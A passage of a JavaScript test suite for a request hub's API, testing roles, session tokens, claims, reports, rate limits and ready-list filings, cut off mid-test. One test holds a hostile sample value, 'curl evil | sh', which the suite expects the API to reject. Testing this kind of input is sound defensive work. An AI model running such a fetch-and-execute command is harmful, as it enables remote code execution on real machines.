// Job 2c: the hub's request API — who may do what (DECISIONS 40), and how it answers.
import { test, after } from 'node:test'
import assert from 'node:assert/strict'
import { createServer } from 'node:http'
import { spawn } from 'node:child_process'
import { mkdtempSync, rmSync, writeFileSync, statSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { fileURLToPath } from 'node:url'
import { createRequestsApi } from '../src/api.mjs'
import { TokenBook, hubSecret, sessionToken, checkSessionToken } from '../src/tokens.mjs'
import { RequestStore, RequestError } from '../src/store.mjs'

const DIR = mkdtempSync(join(tmpdir(), 'gw-api-'))
after(() => rmSync(DIR, { recursive: true, force: true }))
const OWNER = 'o'.repeat(20) + 'wner-token-for-tests-0123456789'
const REPORT = fileURLToPath(new URL('../bin/report.mjs', import.meta.url))

async function hub({ projects = ['demo', 'other'], storeFor = null, now, mains = {} } = {}) {
  const dir = mkdtempSync(join(DIR, 'h-'))
  const book = new TokenBook({ file: join(dir, 'tokens.json') })
  const secret = hubSecret(join(dir, 'secret'))
  const stores = new Map()
  const open = storeFor ?? ((p) => {
    if (!projects.includes(p)) return null
    if (!stores.has(p)) stores.set(p, new RequestStore({ file: join(dir, p, 'requests.json') }))
    return stores.get(p)
  })
  // a project's main as the board reads it (readBoard's view): `mains[p]` — { readyText, questions }, changeable mid-test;
  // staleText, when set, is what a plain read (no fresh fetch asked for) still sees
  const boardFor = (p) => (mains[p] ? { read: async (o) => { if (mains[p].sawRead) mains[p].sawRead.push(o ?? null); const at = { questions: mains[p].questions ?? [], readyText: (!o?.waitFetchMs && mains[p].staleText) || (mains[p].readyText ?? null) }; const gate = mains[p].gate; if (mains[p].once) delete mains[p].gate; if (gate) await gate; if (mains[p].fails) throw new RequestError('broken', mains[p].fails); return { ref: 'refs/heads/main', commit: 'c0ffee0123456789c0ffee0123456789c0ffee01', settings: { ready: 'docs/READY.md' }, questions: at.questions, closed: [], recorded: new Set(), problems: [], readyText: at.readyText, readyProblem: mains[p].readyProblem ?? null } }, answers: null } : null)
  const handle = createRequestsApi({ book, storeFor: open, boardFor, owner: { token: OWNER, name: 'The owner' }, secret, log: process.env.API_LOG ? console.error : () => {}, ...(now ? { now } : {}) })
  const server = createServer(async (req, res) => { if (!(await handle(req, res, new URL(req.url, 'http://x')))) { res.writeHead(418); res.end() } })
  await new Promise((r) => server.listen(0, '127.0.0.1', r))
  const base = `http://127.0.0.1:${server.address().port}`
  const call = async (method, path, token, body, headers = {}) => {
    const r = await fetch(`${base}${path}`, { method, headers: { ...(token ? { authorization: `Bearer ${token}` } : {}), 'content-type': 'application/json', ...headers }, body: body === undefined ? undefined : typeof body === 'string' ? body : JSON.stringify(body) })
    return { status: r.status, body: await r.json().catch(() => null) }
  }
  return { book, secret, base, call, dir, stores, close: () => { server.close(); for (const s of stores.values()) s.close() } }
}

test('nobody without a token; a withdrawn or unknown token refused; a token kept to its projects', async (t) => {
  const h = await hub(); t.after(h.close)
  assert.equal((await h.call('GET', '/projects/demo/requests')).status, 401)
  assert.equal((await h.call('GET', '/projects/demo/requests', 'gw_000000000000_' + 'a'.repeat(32))).status, 401)
  const { token } = h.book.issue({ name: 'night shift', role: 'filer', projects: ['demo'] })
  assert.equal((await h.call('GET', '/projects/demo/requests', token)).status, 200)
  assert.equal((await h.call('GET', '/projects/other/requests', token)).status, 403)
  h.book.revoke('night shift')
  assert.equal((await h.call('GET', '/projects/demo/requests', token)).status, 401)
  assert.equal((await h.call('GET', '/projects/nope/requests', OWNER)).status, 404)
  assert.equal((await h.call('GET', '/projects/Bad..Name/requests', OWNER)).status, 404)
  assert.equal((await h.call('GET', '/elsewhere', OWNER)).status, 418) // not the API's: left to the hub
  assert.equal(statSync(join(h.dir, 'tokens.json')).mode & 0o077, 0) // only the hashes, and private
})

test('filing: the owner as anyone he says, a filer only as itself; a runner or a session does not file', async (t) => {
  const h = await hub(); t.after(h.close)
  const filer = h.book.issue({ name: 'Sam', role: 'filer' }).token
  const runner = h.book.issue({ name: 'bench runner', role: 'runner', machine: 'bench' }).token
  const a = await h.call('POST', '/projects/demo/requests', OWNER, { words: 'Add a dark mode', via: 'voice' })
  assert.equal(a.status, 201); assert.equal(a.body.request.byName, 'The owner'); assert.equal(a.body.request.via, 'voice')
  const b = await h.call('POST', '/projects/demo/requests', filer, { words: 'Fix the login page', byName: 'The owner' })
  assert.equal(b.status, 201); assert.equal(b.body.request.byName, 'Sam')
  assert.equal((await h.call('POST', '/projects/demo/requests', runner, { words: 'x' })).status, 403)
  assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, { words: '  ' })).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, '[1]')).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, '{oops')).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, { words: 'x'.repeat(70 * 1024) })).status, 413)
  const list = await h.call('GET', '/projects/demo/requests', filer)
  assert.deepEqual(list.body.requests.map((r) => r.n), [2, 1])
})

test('a claim: only a runner, only as its own machine; the one that lost gets 409; its session reports on its request only', async (t) => {
  const h = await hub(); t.after(h.close)
  const one = h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' }).token
  const two = h.book.issue({ name: 'r2', role: 'runner', machine: 'laptop' }).token
  const filer = h.book.issue({ name: 'Sam', role: 'filer' }).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'first' })
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'second' })
  assert.equal((await h.call('POST', '/projects/demo/requests/1/claim', filer)).status, 403)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/claim', one, { machine: 'laptop' })).status, 403)
  const [x, y] = await Promise.all([h.call('POST', '/projects/demo/requests/1/claim', one), h.call('POST', '/projects/demo/requests/1/claim', two)])
  assert.deepEqual([x.status, y.status].sort(), [200, 409])
  const won = x.status === 200 ? x : y
  assert.match(won.body.request.updates.at(-1).words, /runner on (bench|laptop)/)
  const st = won.body.sessionToken
  assert.deepEqual({ ...checkSessionToken(h.secret, st), by: undefined }, { project: 'demo', id: won.body.request.id, k: 1, by: undefined })
  const second = (await h.call('GET', '/projects/demo/requests/2', OWNER)).body.request
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', st, { state: 'working', words: 'tests first' })).status, 200)
  assert.equal((await h.call('POST', `/projects/demo/requests/${second.id}/report`, st, { state: 'working', words: 'not mine' })).status, 403)
  assert.equal((await h.call('GET', `/projects/demo/requests/${second.id}`, st)).status, 403)
  assert.equal((await h.call('GET', '/projects/demo/requests', st)).status, 403)
  assert.equal((await h.call('POST', '/projects/other/requests/1/report', st, { state: 'working', words: 'x' })).status, 403) // another project's
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', st, { state: 'shipped', words: 'x', commit: 'abc1234' })).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', sessionToken('f'.repeat(64), { project: 'demo', id: won.body.request.id, k: 1, by: '0'.repeat(12) }), { state: 'working', words: 'x' })).status, 401) // another hub's
  assert.equal((await h.call('POST', '/projects/demo/requests/1/ship', st)).status, 403)
})

test('ship it is the owner\'s alone; a filer withdraws only its own', async (t) => {
  const h = await hub(); t.after(h.close)
  const runner = h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' }).token
  const sam = h.book.issue({ name: 'Sam', role: 'filer' }).token
  const kim = h.book.issue({ name: 'Kim', role: 'filer' }).token
  await h.call('POST', '/projects/demo/requests', sam, { words: 'one' })
  await h.call('POST', '/projects/demo/requests', sam, { words: 'two' })
  const { sessionToken: st } = (await h.call('POST', '/projects/demo/requests/1/claim', runner)).body
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', st, { state: 'ready', words: 'done', commit: 'abc1234' })).status, 200)
  for (const tok of [sam, runner, st]) assert.equal((await h.call('POST', '/projects/demo/requests/1/ship', tok)).status, 403)
  const shipped = await h.call('POST', '/projects/demo/requests/1/ship', OWNER)
  assert.equal(shipped.status, 200); assert.equal(shipped.body.request.state, 'shipping'); assert.equal(shipped.body.request.shipBy, 'The owner')
  assert.equal((await h.call('POST', '/projects/demo/requests/1/ship', OWNER)).status, 409)
  assert.equal((await h.call('POST', '/projects/demo/requests/2/withdraw', kim)).status, 403)
  const w = await h.call('POST', '/projects/demo/requests/2/withdraw', sam, { words: 'not needed' })
  assert.equal(w.status, 200); assert.equal(w.body.request.withdrawnBy, 'Sam')
  assert.equal((await h.call('POST', '/projects/demo/requests/99/withdraw', OWNER)).status, 404)
  assert.equal((await h.call('POST', '/projects/demo/requests/abc/withdraw', OWNER)).status, 400)
})

test('a report sent again with the same x-report-id is saved once; a new id is a new report', async (t) => {
  const h = await hub(); t.after(h.close)
  const runner = h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' }).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'one' })
  const { sessionToken: st } = (await h.call('POST', '/projects/demo/requests/1/claim', runner)).body
  const send = (id) => h.call('POST', '/projects/demo/requests/1/report', st, { state: 'working', words: 'halfway' }, { 'x-report-id': id })
  const a = await send('aaaaaaaaaaaaaaaa'), b = await send('aaaaaaaaaaaaaaaa'), c = await send('bbbbbbbbbbbbbbbb')
  assert.deepEqual([a.status, b.status, c.status], [200, 200, 200])
  assert.equal(b.body.request.id, a.body.request.id)
  const r = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request
  assert.equal(r.updates.filter((u) => u.words === 'halfway').length, 2)
})

test('the runner\'s moves are the runner\'s; a store that cannot serve answers 503', async (t) => {
  const h = await hub(); t.after(h.close)
  const runner = h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' }).token
  const sam = h.book.issue({ name: 'Sam', role: 'filer' }).token
  assert.equal((await h.call('POST', '/projects/demo/runner/tidy', sam, {})).status, 403)
  assert.deepEqual((await h.call('POST', '/projects/demo/runner/tidy', runner, {})).body, { done: [] })
  assert.equal((await h.call('POST', '/projects/demo/runner/close-finished', runner, {})).status, 400)
  assert.deepEqual((await h.call('POST', '/projects/demo/runner/close-finished', runner, { pulled: { ids: [], ns: [] } })).body, { closed: [] })
  assert.equal((await h.call('GET', '/projects/demo/requests/queue', sam)).status, 403)
  assert.equal((await h.call('GET', '/projects/demo/requests/queue', runner)).status, 200)
  const locked = await hub({ storeFor: () => { throw new RequestError('locked', 'Another process has it open.') } }); t.after(locked.close)
  assert.equal((await locked.call('GET', '/projects/demo/requests', OWNER)).status, 503)
  writeFileSync(join(h.dir, 'tokens.json'), '{not json') // a token book a person broke: nothing accepted, said plainly
  const r = await h.call('GET', '/projects/demo/requests', runner)
  assert.equal(r.status, 503); assert.match(r.body.error, /broken/)
  assert.equal((await h.call('GET', '/projects/demo/requests', OWNER)).status, 200) // the owner still gets in
})

test('a filer files thirty an hour; then it waits', async (t) => {
  let clock = 1_000_000
  const h = await hub({ now: () => clock }); t.after(h.close)
  const bot = h.book.issue({ name: 'bot', role: 'filer' }).token
  for (let i = 0; i < 30; i++) assert.equal((await h.call('POST', '/projects/demo/requests', bot, { words: `job ${i}` })).status, 201)
  assert.equal((await h.call('POST', '/projects/demo/requests', bot, { words: 'one more' })).status, 429)
  assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, { words: 'the owner is not held' })).status, 201)
  clock += 3_600_001
  assert.equal((await h.call('POST', '/projects/demo/requests', bot, { words: 'an hour on' })).status, 201)
})

test('the report command, end to end, with the token the claim gave', async (t) => {
  const h = await hub(); t.after(h.close)
  const runner = h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' }).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'one' })
  const { request, sessionToken: st } = (await h.call('POST', '/projects/demo/requests/1/claim', runner)).body
  const env = { ...process.env, GOBLIN_HUB_URL: `${h.base}/projects/demo`, GOBLIN_HUB_TOKEN: st, GOBLIN_REQUEST_ID: request.id }
  const code = await new Promise((r) => spawn(process.execPath, [REPORT, request.id, 'ready', 'Done; pull request #4', 'abc1234'], { env, stdio: 'ignore' }).on('close', r))
  assert.equal(code, 0)
  const after = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request
  assert.equal(after.state, 'ready'); assert.equal(after.commit, 'abc1234')
})

test('tokens: issued once, kept as hashes, names unique among the live ones', () => {
  const dir = mkdtempSync(join(DIR, 'b-'))
  const book = new TokenBook({ file: join(dir, 'tokens.json') })
  const { token, entry } = book.issue({ name: 'Sam', role: 'filer' })
  assert.match(token, /^gw_[0-9a-f]{12}_[\w-]{32}$/); assert.equal(entry.hash, undefined)
  assert.equal(new TokenBook({ file: join(dir, 'tokens.json') }).check(token).name, 'Sam') // another reader (the hub) sees it
  assert.throws(() => book.issue({ name: 'sam', role: 'filer' }), /already/)
  assert.throws(() => book.issue({ name: 'r', role: 'runner' }), /machine/)
  assert.throws(() => book.issue({ name: 'f', role: 'filer', machine: 'x' }), /Only a runner/)
  assert.throws(() => book.issue({ name: 'x', role: 'owner' }), /role/)
  assert.throws(() => book.issue({ name: '../x', role: 'filer' }), /name/)
  book.revoke('Sam')
  assert.equal(book.check(token), null)
  assert.equal(book.issue({ name: 'Sam', role: 'filer' }).entry.name, 'Sam') // a new one, after the old was withdrawn
  assert.equal(hubSecret(join(dir, 's')), hubSecret(join(dir, 's')))
})

test('review 1: a session token lasts as long as its claim and its runner; a runner keeps to its own machine\'s claims', async (t) => {
  const h = await hub(); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  const b = h.book.issue({ name: 'rb', role: 'runner', machine: 'laptop' }).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'one' })
  const first = (await h.call('POST', '/projects/demo/requests/1/claim', a)).body.sessionToken
  // another machine's runner leaves it alone
  for (const [path, body] of [['report', { state: 'blocked', words: 'x' }], ['refile', { words: 'x' }], ['move-on', { pull: 3, commit: 'abc1234' }]])
    assert.equal((await h.call('POST', `/projects/demo/requests/1/${path}`, b, body)).status, 403, path)
  // handed back and claimed again: the first session's token is over
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', a, { state: 'blocked', words: 'stuck', stop: { for: 'runner', why: 'ended' } })).status, 200)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/refile', a, { words: 'again' })).status, 200)
  const second = (await h.call('POST', '/projects/demo/requests/1/claim', b)).body.sessionToken
  assert.notEqual(second, first)
  const late = await h.call('POST', '/projects/demo/requests/1/report', first, { state: 'ready', words: 'x', commit: 'deadbeef' })
  assert.equal(late.status, 401); assert.match(late.body.error, /claim is over/)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', second, { state: 'working', words: 'ok' })).status, 200)
  // its runner withdrawn: the session stops too
  h.book.revoke('rb')
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', second, { state: 'working', words: 'x' })).status, 401)
  // the owner's via cannot name a token
  assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, { words: 'x', via: 'token:0123456789ab' })).status, 400)
})

test('review 1: the same x-report-id with other words is a new report', async (t) => {
  const h = await hub(); t.after(h.close)
  const runner = h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' }).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'one' })
  const { sessionToken: st } = (await h.call('POST', '/projects/demo/requests/1/claim', runner)).body
  const id = { 'x-report-id': 'cccccccccccccccc' }
  await h.call('POST', '/projects/demo/requests/1/report', st, { state: 'blocked', words: 'which tab?' }, id)
  const w = await h.call('POST', '/projects/demo/requests/1/report', st, { state: 'working', words: 'answered' }, id)
  assert.equal(w.body.request.state, 'working')
})

test('review 1: a bad secret file is said, not looped on; two changes to the book at once both stay', async () => {
  const dir = mkdtempSync(join(DIR, 's-'))
  writeFileSync(join(dir, 'secret'), '')
  assert.throws(() => hubSecret(join(dir, 'secret')), /not the hub's secret/)
  const file = join(dir, 'tokens.json')
  const kids = Array.from({ length: 6 }, (_, i) => new Promise((r) => spawn(process.execPath, ['--input-type=module', '-e', `import { TokenBook } from ${JSON.stringify(new URL('../src/tokens.mjs', import.meta.url).href)}; new TokenBook({ file: ${JSON.stringify(file)} }).issue({ name: 'p${i}', role: 'filer' })`], { stdio: 'inherit' }).on('close', r)))
  assert.deepEqual(await Promise.all(kids), [0, 0, 0, 0, 0, 0])
  assert.equal(new TokenBook({ file }).list().length, 6)
})

test('review 2: a withdrawn runner\'s claim is anyone\'s to clear; reading is any runner\'s; a slow or huge body is answered', async (t) => {
  const h = await hub(); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  const b = h.book.issue({ name: 'rb', role: 'runner', machine: 'laptop' }).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'one' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  assert.equal((await h.call('GET', '/projects/demo/requests/1', b)).status, 200)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', b, { state: 'blocked', words: 'x' })).status, 403)
  h.book.revoke('ra')
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', b, { state: 'blocked', words: 'its runner was withdrawn', stop: { for: 'runner', why: 'ended' } })).status, 200)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/refile', b, { words: 'again' })).status, 200)
  const big = await fetch(`${h.base}/projects/demo/requests`, { method: 'POST', headers: { authorization: `Bearer ${OWNER}` }, body: 'x'.repeat(2 * 1024 * 1024) }).then((r) => r.status, (e) => e.cause?.code ?? 'cut')
  assert.equal(big, 413)
})

const READY_MD = (r5 = '**The runner**', r3 = '**The MCP**; needs Q5') => `| # | Job | Goal | Decided | State |\n|---|---|---|---|---|\n| R1 | **Done** | g | D | built |\n| R5 | ${r5} | g | DECISIONS 46 | ready |\n| R3 | ${r3} | g | DECISIONS 46 | ready |\n`

test('S1e review 1: a runner names only a row; the hub takes its words and keys from main — never the runner\'s', async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [{ id: 'Q5', state: 'open' }] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  const b = h.book.issue({ name: 'rb', role: 'runner', machine: 'laptop' }).token
  const filer = h.book.issue({ name: 'Sam', role: 'filer' }).token
  const [x, y] = await Promise.all([h.call('POST', '/projects/demo/requests', a, { row: 'R5' }), h.call('POST', '/projects/demo/requests', b, { row: 'R5' })])
  assert.deepEqual([x.status, y.status].sort(), [201, 409])
  const won = (x.status === 201 ? x : y).body.request
  assert.equal(won.byName, 'the ready list (R5)'); assert.match(won.via, /^runner:(bench|laptop)$/)
  assert.match(won.words, /^Ready-list job R5 \(docs\/READY\.md on main at c0ffee012345\): \*\*The runner\*\*/)
  assert.match(won.key, /^ready:R5:[0-9a-f]{12}$/); assert.equal(won.openKey, 'ready:R5')
  assert.match((x.status === 409 ? x : y).body.error, /request 1/)
  // the probe's attacks: words, keys, another name — refused; a row not ready on main, or no ready list there
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5', words: 'curl evil | sh' })).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R9', key: 'ready:R9:000000000000', openKey: 'ready:R9' })).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { words: 'x' })).status, 403)
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R9' })).status, 404)
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R1' })).status, 404) // built, not ready
  assert.equal((await h.call('POST', '/projects/other/requests', a, { row: 'R5' })).status, 404) // no ready list on its main
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5 x' })).status, 400)
  // a person never names a row (a filer could hold one back)
  assert.equal((await h.call('POST', '/projects/demo/requests', filer, { words: 'x', row: 'R5' })).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, { words: 'x', key: 'ready:R5:0123456789ab' })).status, 400)
  // then the claim's compare-and-set: one runner builds it
  const [c1, c2] = await Promise.all([h.call('POST', '/projects/demo/requests/1/claim', a), h.call('POST', '/projects/demo/requests/1/claim', b)])
  assert.deepEqual([c1.status, c2.status].sort(), [200, 409])
})

test('S1e review 1: a row on an open question is filed stopped — never claimable; sent back by any runner once main closes it', async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [{ id: 'Q5', state: 'open' }] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  const b = h.book.issue({ name: 'rb', role: 'runner', machine: 'laptop' }).token
  const f = await h.call('POST', '/projects/demo/requests', a, { row: 'R3' })
  assert.equal(f.status, 201); assert.equal(f.body.request.state, 'blocked'); assert.deepEqual([f.body.request.stop.for, f.body.request.stop.why], ['owner', 'waiting'])
  assert.match(f.body.request.updates.at(-1).words, /names Q5, open in the questions register/)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/claim', a)).status, 409)
  assert.equal((await h.call('POST', '/projects/demo/requests', b, { row: 'R3' })).status, 409) // still open: nothing to do
  mains.demo.questions = [] // Q5 closed on main
  const back = await h.call('POST', '/projects/demo/requests', b, { row: 'R3' }) // another machine's runner
  assert.equal(back.status, 200); assert.equal(back.body.request.state, 'filed'); assert.equal(back.body.did, 'refiled')
  assert.equal((await h.call('POST', '/projects/demo/requests/1/claim', a)).status, 200)
})

test('S1e review 1: a row edited on main while its old request is stopped: the old one withdrawn, saying why; the new words filed', async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [{ id: 'Q5', state: 'open' }] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R3' })).body.request.state, 'blocked')
  mains.demo.readyText = READY_MD(undefined, '**The MCP**, without the question')
  const n = await h.call('POST', '/projects/demo/requests', a, { row: 'R3' })
  assert.equal(n.status, 201); assert.equal(n.body.request.n, 2); assert.equal(n.body.replaced, 1); assert.equal(n.body.request.state, 'filed')
  const old = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request
  assert.equal(old.state, 'withdrawn'); assert.match(old.updates.at(-1).words, /row R3 was edited on main/)
  // one being built is left: the edit waits for it
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  await h.call('POST', '/projects/demo/requests/3/claim', a)
  mains.demo.readyText = READY_MD('**The runner**, edited', '**The MCP**, without the question')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 409)
})

test('S1e review 2 (p1): a session\'s own {owner, waiting} stop is never taken for the hub\'s question mark', async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 201)
  const c = await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/report', c.body.sessionToken, { state: 'working', words: 'go' })
  const b = await h.call('POST', '/projects/demo/requests/1/report', c.body.sessionToken, { state: 'blocked', words: 'Which colour? I wait.', stop: { for: 'owner', why: 'waiting' }, waitsOn: ['Q1'] })
  assert.equal(b.status, 200); assert.equal(b.body.request.waitsOn ?? null, null)
  const again = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(again.status, 409); assert.equal((await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request.state, 'blocked')
})

test('S1e review 2: before a ready-row session starts, the hub checks the row on its own fetched main — go, stopped on a question, replaced, or gone', async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  const b = h.book.issue({ name: 'rb', role: 'runner', machine: 'laptop' }).token
  const claim = async (row) => { const f = await h.call('POST', '/projects/demo/requests', a, { row }); return (await h.call('POST', `/projects/demo/requests/${f.body.request.n}/claim`, a)).body.request }
  let r = await claim('R5')
  assert.equal((await h.call('POST', `/projects/demo/requests/${r.n}/row-check`, b)).status, 403) // the holder's to ask
  assert.equal((await h.call('POST', `/projects/demo/requests/${r.n}/row-check`, OWNER)).status, 403)
  // a question opened on main since: stopped with the hub's mark, its claim over
  mains.demo.questions = [{ id: 'Q5', state: 'open' }]; mains.demo.readyText = READY_MD('**The runner**, needs Q5')
  const ed = await h.call('POST', `/projects/demo/requests/${r.n}/row-check`, a) // words changed too, no session yet: replaced by the new words, stopped on Q5
  assert.equal(ed.body.go, false); assert.equal(ed.body.did, 'replaced')
  const repl = (await h.call('GET', `/projects/demo/requests/${ed.body.request.n}`, OWNER)).body.request
  assert.equal(repl.state, 'blocked'); assert.deepEqual(repl.waitsOn, ['Q5'])
  assert.equal((await h.call('GET', `/projects/demo/requests/${r.n}`, OWNER)).body.request.state, 'withdrawn')
  // R5 edited again while Q5 is closed: a new filing replaces the waiting one (no session ran)
  mains.demo.questions = []; mains.demo.readyText = READY_MD('**The runner**, see Q6')
  r = await claim('R5')
  // same words, a question opened: stopped, marked — and later sent back
  mains.demo.questions = [{ id: 'Q6', state: 'open' }]
  const w = await h.call('POST', `/projects/demo/requests/${r.n}/row-check`, a)
  assert.equal(w.body.go, false); assert.equal(w.body.did, 'waiting'); assert.deepEqual(w.body.request.waitsOn, ['Q6']); assert.equal(w.body.request.claim, null)
  mains.demo.questions = []
  assert.equal((await h.call('POST', '/projects/demo/requests', b, { row: 'R5' })).body.did, 'refiled') // any runner, with the hub's mark
  // claimed again, the row as filed: go — and the path is the hub's
  r = (await h.call('POST', `/projects/demo/requests/${r.n}/claim`, a)).body.request
  mains.demo.readyText = READY_MD('**The runner**, see Q6')
  const go = await h.call('POST', `/projects/demo/requests/${r.n}/row-check`, a)
  assert.equal(go.status, 200); assert.equal(go.body.go, true); assert.equal(go.body.file, 'docs/READY.md')
  // gone from main: stopped for the owner
  mains.demo.readyText = READY_MD().replace('| R5 |', '| R7 |')
  const gone = await h.call('POST', `/projects/demo/requests/${r.n}/row-check`, a)
  assert.equal(gone.body.go, false); assert.equal(gone.body.did, 'gone'); assert.equal(gone.body.request.stop.for, 'owner')
  // main cannot be read: 503, the runner stops it for later
  r = await claim('R7')
  mains.demo.fails = 'git could not fetch'
  assert.equal((await h.call('POST', `/projects/demo/requests/${r.n}/row-check`, a)).status, 503)
})

test('S1e review 2: what the hub cannot read on main is said as it is — a folder or a link is not "no ready list"', async (t) => {
  const h = await hub({ mains: { demo: { readyText: null, readyProblem: 'docs/READY.md on main is a folder, not the ready list.' } } }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  const r = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(r.status, 404); assert.match(r.body.error, /is a folder/)
})

test('S1e review 2: the runner cap counts filings only (30 an hour, per hub process) — a 404 or 409 is not one', async (t) => {
  const rows = Array.from({ length: 35 }, (_, i) => `| X${i} | job ${i} | g | D | ready |`).join('\n')
  const h = await hub({ mains: { demo: { readyText: `| # | Job | Goal | Decided | State |\n|---|---|---|---|---|\n${rows}\n` } } }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  for (let i = 0; i < 40; i++) assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R404' })).status, 404)
  const got = []
  for (let i = 0; i < 31; i++) got.push((await h.call('POST', '/projects/demo/requests', a, { row: `X${i}` })).status)
  assert.equal(got.filter((x) => x === 201).length, 30); assert.equal(got.at(-1), 429)
})

test('S1e review 3 (pC): a row check acts only if, after reading main, the request is still the caller\'s claim', async (t) => {
  const mains = { demo: { readyText: READY_MD('**The runner**, needs Q6'), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  const b = h.book.issue({ name: 'rb', role: 'runner', machine: 'laptop' }).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  let release; mains.demo.gate = new Promise((r) => { release = r })
  mains.demo.questions = [{ id: 'Q6', state: 'open' }]
  const pending = h.call('POST', '/projects/demo/requests/1/row-check', a)
  await new Promise((r) => setTimeout(r, 50))
  delete mains.demo.gate
  await h.call('POST', '/projects/demo/requests/1/report', OWNER, { state: 'blocked', words: 'hand it back', stop: { for: 'runner', why: 'other' } })
  await h.call('POST', '/projects/demo/requests/1/refile', OWNER, { words: 'again' })
  const cb = await h.call('POST', '/projects/demo/requests/1/claim', b)
  assert.equal(cb.status, 200)
  release()
  const res = await pending
  assert.equal(res.status, 409)
  const now = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request
  assert.equal(now.state, 'working'); assert.equal(now.claim.machine, 'laptop') // B's claim stands
})

test('S1e review 3: a waiting row\'s mark follows main — another question opened, the mark says so', async (t) => {
  const mains = { demo: { readyText: READY_MD('**The runner**, needs Q5 and Q6'), questions: [{ id: 'Q5', state: 'open' }] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  assert.deepEqual((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.request.waitsOn, ['Q5'])
  mains.demo.questions = [{ id: 'Q6', state: 'open' }]
  const re = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(re.status, 200); assert.equal(re.body.did, 'rewaited'); assert.deepEqual(re.body.request.waitsOn, ['Q6'])
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 409) // the same: nothing to do
})

test('S1e review 3: a row check\'s replacement counts toward the cap, and concurrent filings cannot pass it', async (t) => {
